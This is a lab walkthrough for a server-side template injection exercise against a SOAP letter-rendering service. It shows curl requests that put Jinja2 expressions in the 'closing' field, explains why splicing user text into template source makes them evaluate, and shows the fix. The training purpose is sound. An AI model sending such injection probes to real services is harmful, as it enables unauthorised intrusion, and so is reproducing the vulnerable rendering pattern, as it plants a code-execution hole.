# Walkthrough: SOAP letter closing (SOAP-01)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-soap-letter`) · **Account:** `aisha.khan` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/DocumentService`

The responses below are SOAP envelopes whose HTML fields are XML-escaped. `xmllint --xpath 'string(//…)' -`
(package `libxml2-utils`) prints one field unescaped; the `grep` keeps the line that matters.

## 1. Read the WSDL

Sign in as `aisha.khan` and copy the key from **My account → API access**. The Developers page lists
DocumentService with two operations, `ListDocuments` and `GetDocument`, and links its WSDL. The WSDL has more:

```bash
curl -s 'http://127.0.0.1:8580/soap/DocumentService?wsdl' | grep -o '<wsdl:operation name="[A-Za-z]*"' | sort -u
```

```
<wsdl:operation name="GetDocument"
<wsdl:operation name="ListDocuments"
<wsdl:operation name="RenderLetter"
<wsdl:operation name="RenderStatement"
```

`RenderLetter` *prints a letter to a customer on the company letterhead and returns it as HTML*. Its request
element takes `customerAccount`, `subject`, `body` and an optional `closing`, the *closing line above the
sender's name*. Its soapAction is `urn:nexaflow:documents#RenderLetter`.

## 2. Print a letter

```bash
curl -s http://127.0.0.1:8580/soap/DocumentService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:documents#RenderLetter"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//letterHtml)' - | grep -n 'subject\|Dear\|closing'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents">
  <soap:Body>
    <d:RenderLetter>
      <customerAccount>KRD-10053</customerAccount>
      <subject>Delivery schedule for December</subject>
      <body>Thank you for your order. Deliveries continue on the usual schedule.</body>
      <closing>Kind regards {{7*7}}</closing>
    </d:RenderLetter>
  </soap:Body>
</soap:Envelope>
EOF
```

```
18:  <p class="nf-letter-subject" style="margin-top:30px;font-weight:700">Delivery schedule for December</p>
19:  <p>Dear Harry Robertson,</p>
22:  <p class="nf-letter-closing" style="margin-top:26px">Kind regards 49</p>
```

The subject and the body are printed as you sent them; the closing printed `49`. The letter service evaluated
`{{7*7}}`: Jinja2 syntax.

## 3. Compute the designated value

The lab page shows two numbers (here 3007 and 5757). Send their product as an expression, not as a number:

```bash
curl -s http://127.0.0.1:8580/soap/DocumentService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:documents#RenderLetter"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//letterHtml)' - | grep closing
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents">
  <soap:Body>
    <d:RenderLetter>
      <customerAccount>KRD-10053</customerAccount>
      <subject>Delivery schedule for December</subject>
      <body>Thank you for your order. Deliveries continue on the usual schedule.</body>
      <closing>{{3007*5757}}</closing>
    </d:RenderLetter>
  </soap:Body>
</soap:Envelope>
EOF
```

```
  <p class="nf-letter-closing" style="margin-top:26px">17311299</p>
```

The lab page reports *The server computed 3007 × 5757 = 17311299 in the api.soap.letter response*. Typing
`17311299` into the closing does not count: the validator checks that the number is not in anything you sent.

## 4. Why it works

NexaFlow parses the envelope (with defusedxml: no DTDs, no entities), loads the customer and the sender, and
calls the letter service with the four fields. `vulnerable_render()` builds the letter's template source by
replacing the `{{ closing }}` slot of the letterhead with your closing, then compiles the result with
`Environment(autoescape=True).from_string(...)`. Your text has become part of the layout, so Jinja2 evaluates it.
Autoescaping does not help: it escapes the values a template prints, not the template itself.

## 5. The fix

Switch to the patched build and repeat step 3:

```
  <p class="nf-letter-closing" style="margin-top:26px">{{3007*5757}}</p>
```

`secure_render()` loads the letterhead as a fixed file (FileSystemLoader, StrictUndefined) and passes the closing
in the context like the subject and the body, so it is printed as text. Letters with ordinary closings look the
same as before.
